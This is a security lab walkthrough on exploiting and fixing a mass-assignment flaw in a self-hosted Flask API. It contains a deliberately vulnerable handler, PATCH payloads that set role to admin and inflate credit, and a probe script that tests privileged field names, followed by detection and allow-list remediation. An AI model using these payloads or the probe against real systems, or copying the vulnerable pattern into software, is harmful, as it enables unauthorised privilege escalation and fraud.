# Lab: Mass Assignment Privilege Escalation

Escalate a customer account to administrator by adding one field to a profile-update request, against a target that never echoes the field back — and build the differential probe that finds it when the response tells you nothing.

> [!warning] Authorized use only
> Run this only against the disposable target written below, on an isolated host, bound to
> `127.0.0.1`. Mass assignment writes to real records: on a live system a probe that sets `role`,
> `credit` or `verified` is not a read-only test, it is an unauthorised modification, and it may be
> irreversible. Never fuzz field names against production data.

**Module:** Access Control Testing · **Target:** self-hosted Flask API (`app.py`, written below) · **Difficulty:** Intermediate · **Time:** ~50 min · **OWASP:** A01:2021

---

## Objective

Find and exploit a mass-assignment flaw on an endpoint whose response gives you no feedback at all, and leave with a reusable discovery method rather than one payload. By the end you will have:

1. Established that `PATCH /api/account` merges the whole request body into the stored user record.
2. Confirmed that the response is filtered to a public view, so a successful escalation is **silent**.
3. Discovered the exploitable field names with a **differential state probe** — one throwaway account per candidate, testing a privileged endpoint before and after.
4. Escalated `role` to `admin` and read an admin-only endpoint.
5. Escalated `credit` and completed a purchase that was refused seconds earlier.
6. Run `arjun` against the same endpoint, watched it find nothing, and understood precisely why.
7. Applied an allow-list fix and confirmed the escalation stops.

The reason this lab is built around a silent endpoint is that the loud ones — where the API helpfully returns `"role":"admin"` — are already solved by reading the response. The skill worth having is what to do when it does not.

## Prerequisites

Knowledge:

- What an object-mapper does and why "bind the request to the model" is the convenient default in every framework. Background in [[Business-Logic-Vulnerabilities]] and [[Access-Control-Vulnerabilities-in-Web-Applications]].
- Vertical versus horizontal privilege escalation — see [[User-role-can-be-modified-in-user-profile]] for the classic case where the field *is* visible.
- Reading and constructing JSON request bodies by hand.

Tooling:

- `python3` with Flask. Verified here on **Python 3.13.14 / Flask 3.1.3**.
- `curl`, and `python3` for the probe script.
- `arjun` — used in step 6 to demonstrate a negative result. Verified here as **arjun v2.2.7**.

> [!note] No Burp Suite required
> Burp Suite is **not installed on the authoring host**. Intruder over a field-name wordlist is the
> conventional route for step 3 and is documented at
> [PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/intruder); the differential
> probe written below does the same job and, because it re-checks a *privileged endpoint* rather
> than the response body, it works on targets where Intruder's response-length diffing would show
> nothing.

## Environment Setup

### 1. Check the port

```bash
ss -ltn | grep ':5002' || echo 'port 5002 free'
```

### 2. Write the target

```bash
mkdir -p ~/labs/mass-assignment && cd ~/labs/mass-assignment
```

Save as `app.py`:

```python
import uuid
from flask import Flask, request, jsonify

app = Flask(__name__)
USERS = {}
SESSIONS = {}

def public_view(u):
    """The account endpoint deliberately hides the privileged fields."""
    return {k: u[k] for k in ("username", "email", "display_name")}

@app.post("/api/register")
def register():
    b = request.get_json(silent=True) or {}
    if not b.get("username") or not b.get("password"):
        return jsonify(error="username and password required"), 400
    u = {
        "username": b["username"],
        "password": b["password"],
        "email": b.get("email", ""),
        "display_name": b.get("display_name", b["username"]),
        # --- fields the client must never control -------------------------
        "role": "customer",
        "credit": 0,
        "email_verified": False,
    }
    USERS[u["username"]] = u
    tok = uuid.uuid4().hex
    SESSIONS[tok] = u["username"]
    return jsonify(token=tok, account=public_view(u)), 201

def current():
    tok = request.headers.get("Authorization", "").replace("Bearer ", "")
    name = SESSIONS.get(tok)
    return USERS.get(name) if name else None

@app.get("/api/account")
def get_account():
    u = current()
    if not u: return jsonify(error="unauthorized"), 401
    return jsonify(account=public_view(u))

@app.patch("/api/account")
def patch_account():
    u = current()
    if not u: return jsonify(error="unauthorized"), 401
    b = request.get_json(silent=True) or {}
    u.update(b)                      # <-- MASS ASSIGNMENT
    return jsonify(account=public_view(u))

@app.get("/api/admin/reports")
def reports():
    u = current()
    if not u: return jsonify(error="unauthorized"), 401
    if u.get("role") != "admin":
        return jsonify(error="forbidden"), 403
    return jsonify(report="flag{mass-assignment-to-admin}", users=list(USERS))

@app.post("/api/checkout")
def checkout():
    u = current()
    if not u: return jsonify(error="unauthorized"), 401
    if u["credit"] < 100:
        return jsonify(error="insufficient credit", credit=u["credit"]), 402
    u["credit"] -= 100
    return jsonify(order="confirmed", remaining=u["credit"])

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5002)
```

The single vulnerable line is `u.update(b)`. Every framework has its own spelling of it — `Model.objects.update(**request.data)`, `entity.assign(req.body)`, `$user->fill($request->all())`, `mapper.readerForUpdating(user).readValue(json)` — and in every one of them it is the *shortest* way to write the endpoint.

### 3. Start it and register an account

```bash
python3 app.py &
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"carlos","password":"hunter2","email":"carlos@example.net"}' \
  http://127.0.0.1:5002/api/register
```

```json
{"account":{"display_name":"carlos","email":"carlos@example.net","username":"carlos"},"token":"44367230c4384cc18bef708ed937e701"}
```

Export the token; every request below uses it.

```bash
export T=44367230c4384cc18bef708ed937e701   # use the value your run produced
```

---

## Walkthrough

### Step 1 — Establish the two baselines that will act as your oracles

Do not start by fuzzing. Start by finding something that is *currently refused* and that you would expect a privileged field to change.

```http
GET /api/admin/reports HTTP/1.1
Host: 127.0.0.1:5002
Authorization: Bearer 44367230c4384cc18bef708ed937e701
```

```text
HTTP/1.1 403 FORBIDDEN

{"error":"forbidden"}
```

```http
POST /api/checkout HTTP/1.1
Host: 127.0.0.1:5002
Authorization: Bearer 44367230c4384cc18bef708ed937e701
```

```text
HTTP/1.1 402 PAYMENT REQUIRED

{"credit":0,"error":"insufficient credit"}
```

Two independent oracles: a **vertical** one (`403`, an authorisation decision) and a **business-logic** one (`402`, a balance check). Every candidate field will be judged by whether it moves one of them.

### Step 2 — Show that the response is useless as feedback

Send a legitimate update alongside a hostile one:

```http
PATCH /api/account HTTP/1.1
Host: 127.0.0.1:5002
Authorization: Bearer 44367230c4384cc18bef708ed937e701
Content-Type: application/json

{"display_name":"Carlos","role":"admin","credit":99999}
```

```json
{"account":{"display_name":"Carlos","email":"carlos@example.net","username":"carlos"}}
```

`200 OK`. The display name changed. **`role` and `credit` are not mentioned anywhere in the response** — not accepted, not rejected, not echoed. Response-length diffing sees nothing; a scanner comparing bodies sees nothing.

Now re-ask both oracles:

```bash
curl -s -H "Authorization: Bearer $T" http://127.0.0.1:5002/api/admin/reports; echo
curl -s -X POST -H "Authorization: Bearer $T" http://127.0.0.1:5002/api/checkout; echo
```

```text
{"report":"flag{mass-assignment-to-admin}","users":["carlos"]}
{"order":"confirmed","remaining":99899}
```

Both flipped. The escalation was total and completely invisible in the response to the request that caused it. This is the property that makes mass assignment worth its own lab: **the feedback channel is a different endpoint**.

### Step 3 — Build the differential state probe

Now generalise it. The method: for each candidate field name, create a **throwaway account**, record both oracles, send the field, record both oracles again, and report any change. A fresh account per candidate matters — otherwise the first success contaminates every later result.

Save as `probe.py`:

```python
#!/usr/bin/env python3
"""Differential mass-assignment probe: one throwaway account per candidate field,
then re-test a privileged endpoint for a state change."""
import json, urllib.request, urllib.error, uuid

BASE = "http://127.0.0.1:5002"
CANDIDATES = [("role", "admin"), ("is_admin", True), ("admin", True),
              ("isAdmin", True), ("credit", 99999), ("email_verified", True),
              ("user_type", "admin"), ("plan", "enterprise")]

def call(method, path, data=None, token=None):
    req = urllib.request.Request(BASE + path, method=method)
    if token: req.add_header("Authorization", "Bearer " + token)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, body) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"{}")

def fresh():
    name = "probe-" + uuid.uuid4().hex[:8]
    _, r = call("POST", "/api/register", {"username": name, "password": "x"})
    return r["token"]

for field, value in CANDIDATES:
    t = fresh()
    before_admin, _ = call("GET",  "/api/admin/reports", token=t)
    before_pay,  _  = call("POST", "/api/checkout",      token=t)
    call("PATCH", "/api/account", {field: value}, token=t)
    after_admin, _  = call("GET",  "/api/admin/reports", token=t)
    after_pay,  _   = call("POST", "/api/checkout",      token=t)
    changed = (before_admin != after_admin) or (before_pay != after_pay)
    print("%-16s admin %s->%s  checkout %s->%s  %s" %
          (field, before_admin, after_admin, before_pay, after_pay,
           "<== ACCEPTED" if changed else ""))
```

```bash
python3 probe.py
```

```text
role             admin 403->200  checkout 402->402  <== ACCEPTED
is_admin         admin 403->403  checkout 402->402  
admin            admin 403->403  checkout 402->402  
isAdmin          admin 403->403  checkout 402->402  
credit           admin 403->403  checkout 402->200  <== ACCEPTED
email_verified   admin 403->403  checkout 402->402  
user_type        admin 403->403  checkout 402->402  
plan             admin 403->403  checkout 402->402  
```

Two hits out of eight, each detected by a *different* oracle. `role` moved the authorisation oracle; `credit` moved the business-logic one. Neither would have been found by looking at the `PATCH` response.

Note that `email_verified` shows as not accepted only because this target has no endpoint that reveals it — a false negative caused by a missing oracle, not by a working control. Say that in a report: **"tested, no observable effect" is not the same as "not writable"**, and the honest phrasing matters.

### Step 4 — Where the candidate names come from

Do not guess in the dark. In priority order:

1. **The registration response and any other endpoint's output.** Fields the API returns anywhere are fields the model has.
2. **Other roles' views.** An admin-facing `GET /api/admin/users/1` typically returns the full object including `role`.
3. **The client bundle.** TypeScript interfaces, GraphQL schemas, Redux state shapes and form validation schemas all name model fields — see [[Analyzing-JavaScript-Files]].
4. **Error messages.** A validation error naming an unexpected field is a gift.
5. **The framework's conventions.** Rails and Laravel name things `admin`, `is_admin`, `role`; Django emits `is_staff`, `is_superuser`; Spring often uses `authorities` or `roles`.
6. **The source, if you have it** — `grep` the model definition. See [[Framework-Specific-Review]].

### Step 5 — Test the other injection points, not just the update endpoint

Mass assignment lives wherever a body is bound to a model, and the *registration* endpoint is frequently more permissive than the update endpoint because nobody thinks of a not-yet-existing user as privileged:

```http
POST /api/register HTTP/1.1
Host: 127.0.0.1:5002
Content-Type: application/json

{"username":"mallory","password":"x","role":"admin"}
```

In this target the registration handler builds its dict field by field, so the injected `role` is ignored — a **correctly written** endpoint sitting next to a broken one, which is the normal state of a real codebase. Confirm it yourself with the probe rather than assuming symmetry; the whole point of the exercise is that the two handlers were written by different people on different days.

Also test:

- **Nested objects** — `{"profile":{"role":"admin"}}` where the merge is recursive.
- **Arrays** — `{"roles":["admin"]}` where the field is a collection.
- **Alternate content types** — form-encoded or XML bodies routed through a different binder with different rules.
- **`PUT` versus `PATCH`** — a `PUT` handler that replaces the whole object often skips the allow-list a `PATCH` handler applies.
- **Method override** — `X-HTTP-Method-Override: PATCH` on a `POST`, covered in [[Method-based-access-control-can-be-circumvented]].

### Step 6 — Watch automated parameter discovery fail, and understand why

`arjun` is the right tool for finding *hidden parameters that change a response*. Point it at this endpoint:

```bash
printf 'role\ncredit\nemail_verified\nis_admin\nadmin\nusername\nplan\n' > words.txt
arjun -u http://127.0.0.1:5002/api/account -m JSON \
      --headers "Authorization: Bearer $T" -w words.txt -c 3 -t 5
```

```text
    _
   /_| _ '
  (  |/ /(//) v2.2.7
      _/      

[*] Scanning 0/1: http://127.0.0.1:5002/api/account
[*] Probing the target for stability
[*] Analysing HTTP response for anomalies
[*] Logicforcing the URL endpoint
[!] Processing chunks: 1/2     [!] Processing chunks: 2/2     [!] No parameters were discovered.
```

Nothing found — and that is the correct result for the tool, not a bug in it. `arjun` infers a parameter's existence from a change in the response to the *same* request. This endpoint's response is filtered to `public_view()`, so accepting `role` produces a byte-identical response to ignoring it. The signal `arjun` needs does not exist.

The generalisable lesson: **automated parameter discovery finds parameters that are reflected; mass assignment is a class where the effect is stored, not reflected.** That is why step 3's probe re-queries a *different* endpoint. Write this reasoning into your report — "the scanner found nothing" is a much weaker sentence than "the scanner cannot find this class here, for this reason, so it was tested manually."

---

## Expected Result

> [!success] Proof of exploitation
> A `PATCH /api/account` body of `{"display_name":"Carlos","role":"admin","credit":99999}` returned
> `200 OK` with a response mentioning **neither** injected field. Immediately afterwards,
> `GET /api/admin/reports` changed from **`403 FORBIDDEN`** to `200 OK` returning
> `flag{mass-assignment-to-admin}`, and `POST /api/checkout` changed from **`402 PAYMENT REQUIRED`**
> to `{"order":"confirmed","remaining":99899}`. The differential probe reproduced both hits from a
> clean account per candidate — `role` via the `403→200` oracle and `credit` via the `402→200`
> oracle — while `arjun` v2.2.7 reported "No parameters were discovered" against the same endpoint.

## Detection

Mass assignment is detectable, but only if you instrument the **write**, not the request.

| Source | Signal |
| --- | --- |
| Application audit log | A change to a privileged column (`role`, `credit`, `is_verified`, `tenant_id`) whose actor is the record's own owner and whose source endpoint is a self-service profile route. This is the definitive signal. |
| Database audit / CDC stream | `UPDATE users SET role=…` originating from the profile handler rather than the admin handler. Group by (column, code path). |
| API gateway log | `PATCH`/`PUT` bodies containing keys outside the endpoint's published schema — trivial to compute if you have an OpenAPI document, and a strong reason to have one. |
| Application access log | Bursts of registrations followed immediately by a `PATCH` and a probe of a privileged route — the shape of step 3's probe, from the defender's chair. |
| Authorization service | A principal whose effective role changed without a corresponding admin action. |

What a defender will **not** see: anything unusual in the response, because there is nothing unusual in the response — the endpoint returned `200` with a well-formed body, exactly as designed. Nor will a WAF help; the request contains no payload, only an extra well-formed JSON key. Signature-based detection has nothing to match on.

The practical rule is therefore an invariant check rather than a pattern match: *the set of columns writable by a self-service endpoint is fixed and known; alert on any write outside it.* If the code cannot tell you that set, that is itself the finding.

## Remediation

**1. Bind to an explicit allow-list.** The only fix that generalises:

```python
EDITABLE = {"email", "display_name"}          # everything else is server-owned

@app.patch("/api/account")
def patch_account():
    u = current()
    if not u: return jsonify(error="unauthorized"), 401
    b = request.get_json(silent=True) or {}
    unknown = set(b) - EDITABLE
    if unknown:
        return jsonify(error="unknown fields", fields=sorted(unknown)), 400
    u.update({k: b[k] for k in b if k in EDITABLE})
    return jsonify(account=public_view(u))
```

Two properties matter. The allow-list is **positive** — a field added to the model next quarter is not editable until somebody says so. And it **rejects** unknown fields loudly rather than dropping them silently, which turns an attacker's probe into an alertable `400` instead of a silent no-op. That second choice is a deliberate trade: it tells the attacker which names exist. Reject-and-log is usually the right call, because the alternative hides your own bugs from you too.

The equivalent in the frameworks you will actually meet:

| Framework | The control |
| --- | --- |
| Rails | Strong parameters — `params.require(:user).permit(:email, :display_name)` |
| Laravel | `$fillable` on the model (never `$guarded = []`) |
| Django REST Framework | An explicit `fields` list on the serializer, plus `read_only_fields` |
| Spring | A dedicated DTO per endpoint, or `@JsonIgnoreProperties` / `@InitBinder` `setDisallowedFields` |
| ASP.NET Core | A view model per endpoint, or `[Bind]` with an explicit include list |

**2. Use a request DTO, not the persistence model.** The most durable version of the same idea: the type the endpoint deserialises into physically has no `role` field, so there is nothing to assign. This removes the vulnerability rather than filtering it, and it survives refactoring.

**3. Enforce the invariant a second time at the boundary that matters.** Even with the allow-list, the authorisation check should not trust a column the profile handler can reach. Derive `role` from a separate table that only the admin service can write, so a regression in the profile endpoint cannot grant privilege at all.

Defence in depth, in priority order:

1. Explicit allow-list or per-endpoint DTO — removes the class.
2. Reject unknown fields with `400` and log them — converts probing into signal.
3. Server-owned fields in a separate store with a separate write path — limits blast radius.
4. Audit log on every privileged-column write, with the originating handler recorded.
5. A contract test per endpoint asserting that sending each privileged field has no effect — this is the test that stops the bug coming back.

The tempting-but-wrong fix is a deny-list (`for k in ("role","credit"): b.pop(k, None)`). It is correct on the day it is written and wrong the moment somebody adds `is_superuser` to the model.

## Cleanup

```bash
pkill -f 'python3 app.py'
rm -rf ~/labs/mass-assignment
```

The user store is in memory, so stopping the process discards every throwaway probe account. If you adapted this lab to a database-backed target, drop and recreate it — the probe deliberately creates one account per candidate and leaves them behind.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Every request returns `401` | Token missing or stale; the store is in memory and resets on restart. | Re-register, re-export `$T`. |
| `PATCH` returns `405` | `curl` sent `POST`. | Use `-X PATCH` explicitly, and check no proxy is rewriting the method. |
| Body ignored entirely | `Content-Type: application/json` missing, so `get_json` returned `None`. | Always send the header; `silent=True` hides the error by design. |
| Probe reports every field as ACCEPTED | The probe reused one account and the first hit contaminated the rest. | Confirm `fresh()` is called inside the loop. |
| Probe reports nothing at all | Both oracles already return `200` — a previous run left the account privileged. | Restart the server to clear state. |
| `arjun` errors on the JSON mode flags | Version differences in the CLI. | Check `arjun --help` for your build; the negative result in step 6 is the point, not the flags. |

## References

- OWASP API Security Top 10 — API6:2019/API3:2023 family, Broken Object Property Level Authorization: <https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/>
- OWASP Mass Assignment Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html>
- OWASP Web Security Testing Guide — Testing for Mass Assignment: <https://owasp.org/www-project-web-security-testing-guide/>
- CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes: <https://cwe.mitre.org/data/definitions/915.html>
- Rails Action Controller — Strong Parameters: <https://guides.rubyonrails.org/action_controller_overview.html#strong-parameters>
- Django REST Framework — Serializer fields and `read_only_fields`: <https://www.django-rest-framework.org/api-guide/serializers/>
- arjun — HTTP parameter discovery suite: <https://github.com/s0md3v/Arjun>

## Related

- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the class this finding belongs to and how to rate it.
- [[User-role-can-be-modified-in-user-profile]] — the visible-field version of the same bug, where the response gives it away.
- [[Business-Logic-Vulnerabilities]] — the `credit` half of this lab, where the impact is financial rather than administrative.
- [[Method-based-access-control-can-be-circumvented]] — the adjacent trick of reaching a stricter handler through a different verb.
- [[Trust-Boundary-Confusion]] — why the profile handler and the admin handler disagree about who owns a field.
- [[Framework-Specific-Review]] — where each framework's binder is configured and what "safe by default" means per stack.
- [[Analyzing-JavaScript-Files]] — mining the client bundle for the model field names step 4 needs.
- [[Access-Control-Matrix-Project]] — the capstone that works this across every role and endpoint rather than one field.
- [[Lab-Juice-Shop-Broken-Access-Control]] — the horizontal-escalation companion drill.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
